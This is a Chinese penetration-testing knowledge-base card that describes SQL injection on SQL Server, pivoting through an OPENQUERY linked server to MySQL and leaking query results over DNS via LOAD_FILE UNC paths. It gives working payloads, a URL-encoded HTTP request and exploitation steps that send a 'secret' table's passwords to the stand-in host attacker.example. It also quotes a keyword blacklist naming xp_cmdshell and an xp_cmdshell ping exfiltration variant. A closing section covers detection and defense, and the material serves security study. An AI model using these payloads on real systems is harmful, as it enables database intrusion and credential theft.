---
id: web-generic-sqli-mssql-linked-server-openquery-mysql-loadfile-unc-dns-oob
title: MSSQL 链接服务器 OPENQUERY 跨库打 MySQL：无回显时用 MySQL LOAD_FILE 的 UNC 路径做 DNS 带外取数
type: scenario
domain: web
path: web/generic/sqli
technique: mssql-linked-server-openquery-mysql-loadfile-unc-dns-oob
tags:
- sqli
- mssql
- mysql
- linked-server
- openquery
- dns-oob
- load-file
- unc
- blind-injection
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1500
  verified_at: '2026-12-22T02:47:29+08:00'
  notes: 已对照原文核对：SQL Server PDO 连接、查询 select message from not_here_too where id=$id、黑名单 EXEC|xp_cmdshell|sp_configure|xp_reg(.*)|CREATE|DROP|declare|if|insert|into|outfile|dumpfile|sleep|wait|benchmark、注释 linkname:mysql、payload 1 union select * from openquery(mysql,'select load_file(concat(...select password from secret...))')、无回显走 DNS OOB，均与原文一致；占位域名已匿名化。dedup 与 xp_dirtree/OPENDATASOURCE/通用 DNSLog 等卡区分成立。
url: /docs/web/generic/sqli/web-generic-sqli-mssql-linked-server-openquery-mysql-loadfile-unc-dns-oob/
draft: false
kb_aliases:
- SQL Server 链接服务器 MySQL 注入
- OPENQUERY mysql 注入
- linked server openquery 跨库
- MySQL load_file UNC DNS 带外
- 无回显跨库注入 DNS 外带
- SQL Server 链到 MySQL 盲注
---

## 一句话结论

注入点在 SQL Server 上执行、但目标数据在 MySQL 链接服务器里，且页面无回显、常见危险关键字被黑名单拦掉时，可用 T-SQL `union select * from openquery(<链接服务器名>, '<MySQL 任意语句>')` 借链接服务器把任意 MySQL 查询透传过去；盲取数据时让 MySQL 执行 `load_file(concat('\\\\', (select ...), '.<攻击者域名>\\a.txt'))`，由 MySQL 主机（Windows）解析该 UNC 主机名，把数据当子域名经 DNS 带出。

## 原理

- **链接服务器与 OPENQUERY**：SQL Server 可以把其他数据库（含 MySQL）配置成 linked server；`openquery(linked_server, 'query')` 会把第二个参数里的语句原样透传给那个 DBMS 执行，并把结果集当作本实例的一张行源参与查询。因此一个打在 SQL Server 上的 `UNION` 注入可以直接跑 MySQL 的 SQL——包括 MySQL 独有的 `load_file`、`concat` 等。
- **MySQL LOAD_FILE 的 UNC 触发 DNS**：MySQL 在 Windows 上解析 `load_file('\\host\share\file')` 这类 UNC 路径时，会先对 `host` 做名字解析（SMB 握手前的 DNS 查询）。用 `concat('\\\\', <数据>, '.attacker.example\\a.txt')` 把查询结果拼进主机名，DNS 解析请求就带着 `<数据>.attacker.example` 到达攻击者的权威 DNS / DNSLog 平台，看解析日志即可还原数据。
- **为什么能绕过黑名单**：本例过滤正则只拦截 `EXEC|xp_cmdshell|sp_configure|xp_reg(.*)|CREATE|DROP|declare|if|insert|into|outfile|dumpfile|sleep|wait|benchmark`，没有拦 `union`/`select`/`from`/`openquery`/`load_file`/`concat`，也没想到参数会被转发到第二个数据库执行；被当成无害的普通字符串的 MySQL 函数名成为带外通道。
- **为什么需要 OOB**：页面不回显查询结果、`sleep`/`benchmark` 等延时函数被禁，布尔盲注也可以但效率低；DNS 带外一次请求即可回传一段数据，适合这种「能跑子查询但看不到输出」的盲注场景。
- **约束**：LOAD_FILE 需要 MySQL 的 FILE 权限、`secure_file_priv` 允许该 UNC 路径，且 MySQL 运行在 Windows（Linux 上 `\\host\share` 不会触发 DNS）；DNS 标签最长 63 字节、完整域名 253 字节，长数据要 `hex`/`substr` 分段。UNION 时列数要与外层查询对齐（本例外层只取 `message` 一列，`select load_file(...)` 也返回一列）。

## 触发条件

- 存在 SQL 注入，且语句在 SQL Server 实例上执行（如 PHP 的 `PDO("sqlsrv:Server=...")` / mssql 扩展），注入点能 `UNION` 或至少能写子查询。
- 该 SQL Server 配置了指向 MySQL 的链接服务器，攻击者可获知其名称（本例源码注释里直接写明，或可查 `sys.servers`/报错）。
- MySQL 侧：Windows 主机、当前 MySQL 账号有 FILE 权限、`secure_file_priv` 未限制该路径；目标主机能向外做 DNS 解析。
- 攻击者拥有可查看解析记录的域名（DNSLog 平台或自建权威 DNS）。

## 利用步骤

1. 确认是 SQL Server 并且可注入（单引号/数字拼接差异），同时留意是否存在链接服务器（源码注释、报错、`select * from sys.servers` 回显）。
2. 用 `openquery(<链接服务器名>, 'select 1')` 试探透传是否可用，并调整 UNION 的列数与类型对齐外层查询。
3. 准备 DNSLog 域名，先在 MySQL 里做可达性测试：`openquery(mysql,'select load_file(concat("\\\\","test",".attacker.example\\a.txt"))')`，看 DNS 平台是否收到 `test.attacker.example`。
4. 把要取的查询塞进主机名：`openquery(mysql,'select load_file(concat("\\\\",(select password from secret),".attacker.example\\a.txt"))')`，在 DNS 日志读取 `<password>.attacker.example`。
5. 数据过长或不适合域名标签时用 `hex(substr(...))` 分段多次查询；若 UNION 结果有回显，直接 `union select * from openquery(mysql,'select ...')` 取回显即可，无需 DNS。

## PoC

注入点：`select message from not_here_too where id = $id`（SQL Server 执行，无回显，`sleep` 等被黑名单拦）。

```text
1 union select * from openquery(mysql,'select load_file(concat("\\\\",(select password from secret),".attacker.example\\a.txt"))')
```

URL 形式（放到 id 参数里，注意转义）：

```http
GET /?id=1%20union%20select%20*%20from%20openquery(mysql,'select%20load_file(concat(%22%5C%5C%5C%5C%22,(select%20password%20from%20secret),%22.attacker.example%5C%5Ca.txt%22))') HTTP/1.1
Host: target
```

MySQL 在 Windows 上解析 UNC 主机名时发出的 DNS 查询为：

```text
<password>.attacker.example
```

## 变体与关联

- **同族带外手法**：通用 MySQL `LOAD_FILE` UNC DNS 带外见 `web-generic-sqli-dnslog-oob-exfiltration`；MSSQL 侧用 `xp_cmdshell 'ping -n 1 <data>.attacker.example'`、`fn_xe_file_target_read_file`/`fn_trace_gettable` 的 UNC 路径等见 `web-generic-sqli-mssql-dns-oob-fn-xe-trace-file-unc`、`web-generic-sqli-mssql-xp-dirtree-dns-oob-exfil`；MSSQL 堆叠注入用 `OPENDATASOURCE` 外带到自建 SQL Server 见 `web-generic-sqli-mssql-stacked-opendatasource-oob-exfil`。
- **链接服务器其它用法**：`EXEC ('...') AT <linked_server>` 或 `OPENROWSET` / 四段式 `[linked].[db].[schema].[table]`；链接服务器做提权见 `pentest-privilege-escalation-mssql-linked-server-exec-at-xpcmdshell`。
- **不是 Windows 的 MySQL**：`LOAD_FILE(UNC)` 不触发 DNS，可改走 UNION 回显、报错注入、布尔盲注，或利用 MySQL 字符集/`LOAD DATA LOCAL` 类手法。
- **边界**：`secure_file_priv` 非空、MySQL 账号无 FILE 权限、SQL Server 未配置链接服务器或注入点无 UNION 权限时，该链失败。

## 检测与防御

- **代码侧**：参数化查询，禁止把输入拼进 SQL；对 `openquery`、`load_file`、`concat` 等也纳入 SQL 注入检测，不要只黑名单少数关键字。
- **数据库侧**：应用账号最小权限（不给 FILE、不给链接服务器访问）；在 SQL Server 上收紧或禁用不必要的 linked server；MySQL 设置 `secure_file_priv`、禁用 `load_file` 对 UNC 的访问；必要时关闭命名管道。
- **网络侧**：数据库主机不应能直接出外网 DNS/ SMB（出口白名单）；限制 445 等出站端口；监控数据库进程触发的异常 DNS 解析。
- **检测**：Web 输入里出现 `openquery`/`load_file`/`\\\\` UNC 形态；SQL Server 日志中 OPENQUERY 透传到外部 DBMS；DNS 日志里出现由数据库服务器发起的 `*.attacker.example` 解析；数据库向外部 445 端口发起连接。
